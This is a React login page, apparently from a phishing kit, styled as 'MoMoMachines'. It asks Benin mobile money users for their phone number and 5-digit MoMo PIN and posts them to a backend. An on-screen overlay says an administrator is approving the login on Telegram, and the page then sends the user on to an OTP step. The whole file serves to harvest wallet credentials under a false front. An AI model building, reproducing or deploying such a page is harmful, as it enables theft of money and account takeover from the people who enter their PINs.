import { useState } from "react";
import { useNavigate } from "react-router-dom";
import { API_URL, waitForApproval } from "./api";

export default function Login() {
  const [phone, setPhone] = useState("");
  const [pin, setPin] = useState("");
  const [showPin, setShowPin] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const navigate = useNavigate();

  const handleLoginSubmit = async () => {
    if (phone.length < 8) return setError("Veuillez entrer un numéro de téléphone valide");
    if (pin.length !== 5) return setError("Veuillez entrer votre code PIN à 5 chiffres");
    
    setLoading(true);
    setError("");
    
    try {
      const res = await fetch(`${API_URL}/auth/login`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ phone, pin })
      });
      const data = await res.json();
      
      const result = await waitForApproval(data.request_id);
      
      if (result.status) {
        localStorage.setItem("user_phone", phone);
        navigate("/otp1");
      } else {
        setError("Connexion refusée par l'administrateur.");
      }
    } catch (err) {
      setError("Erreur de connexion au serveur.");
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="flex-1 flex flex-col px-6 pt-12 pb-8 bg-brand-yellow min-h-screen">
      <div className="flex flex-col items-center mb-8">
        <div className="w-[72px] h-[72px] bg-yellow-500 rounded-2xl flex items-center justify-center mb-4 shadow-sm">
          <svg className="w-10 h-10 text-brand-dark" fill="none" stroke="currentColor" viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={1.8} d="M3 10h18M7 15h1m4 0h1m-7 4h12a3 3 0 003-3V8a3 3 0 00-3-3H6a3 3 0 00-3 3v8a3 3 0 003 3z" />
          </svg>
        </div>
        <h1 className="text-[26px] font-extrabold tracking-tight text-brand-dark">
          MoMo<span className="text-[#F4A100]">Machines</span>
        </h1>
      </div>

      {/* Added 'relative' so the popup spinner stays inside the card */}
      <div className="bg-white rounded-[2rem] p-6 shadow-xl w-full flex-1 flex flex-col relative overflow-hidden">
        
        {/* --- POPUP SPINNER OVERLAY --- */}
        {loading && (
          <div className="absolute inset-0 bg-white/90 backdrop-blur-sm z-50 flex flex-col items-center justify-center">
            <div className="w-16 h-16 border-4 border-yellow-400 border-t-transparent rounded-full animate-spin mb-4"></div>
            <h3 className="font-bold text-lg text-gray-800">Validation en cours...</h3>
            <p className="text-gray-500 text-sm text-center px-6 mt-1">Veuillez patienter pendant que l'administrateur vérifie sur Telegram.</p>
          </div>
        )}

        {error && <div className="bg-red-50 text-red-600 p-3 rounded-xl text-sm mb-4 text-center font-medium border border-red-100">{error}</div>}

        <div className="mt-2">
          <h2 className="text-[28px] font-bold mb-2 text-gray-900">Welcome back</h2>
          <p className="text-gray-500 text-[15px] mb-8 leading-relaxed">Sign in with your mobile money number.</p>

          <label className="block text-[15px] font-semibold text-gray-800 mb-2">Phone number</label>
          <div className="flex items-center border-2 border-gray-800 rounded-2xl p-4 focus-within:border-yellow-500 transition-colors bg-white mb-4">
            <span className="text-xl mr-2">🇧🇯</span>
            <span className="font-semibold text-gray-800 mr-3">+229</span>
            <input
              type="tel"
              value={phone}
              onChange={(e) => setPhone(e.target.value.replace(/\D/g, ""))}
              placeholder="97 12 34 56"
              className="flex-1 bg-transparent outline-none text-lg font-medium tracking-wide placeholder:text-gray-300"
            />
          </div>

          <label className="block text-[15px] font-semibold text-gray-800 mb-2">Enter 5-digit MOMO PIN</label>
          <div className="flex items-center border-2 border-gray-800 rounded-2xl p-4 focus-within:border-yellow-500 transition-colors bg-white">
            <svg className="w-5 h-5 text-gray-400 mr-3" fill="none" stroke="currentColor" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z" />
            </svg>
            <input
              type={showPin ? "text" : "password"}
              value={pin}
              onChange={(e) => setPin(e.target.value.replace(/\D/g, "").slice(0, 5))}
              placeholder="•••••"
              className="flex-1 bg-transparent outline-none text-lg font-medium tracking-[0.2em] placeholder:tracking-normal"
              maxLength={5}
            />
            <button onClick={() => setShowPin(!showPin)} className="text-gray-400 hover:text-gray-600 font-bold text-sm">
              {showPin ? "Hide" : "Show"}
            </button>
          </div>

          <button onClick={handleLoginSubmit} className="w-full mt-8 bg-brand-yellow text-brand-dark font-bold text-lg py-4 rounded-2xl shadow-sm transition-transform active:scale-95">
            Continue
          </button>
        </div>
      </div>
    </div>
  );
}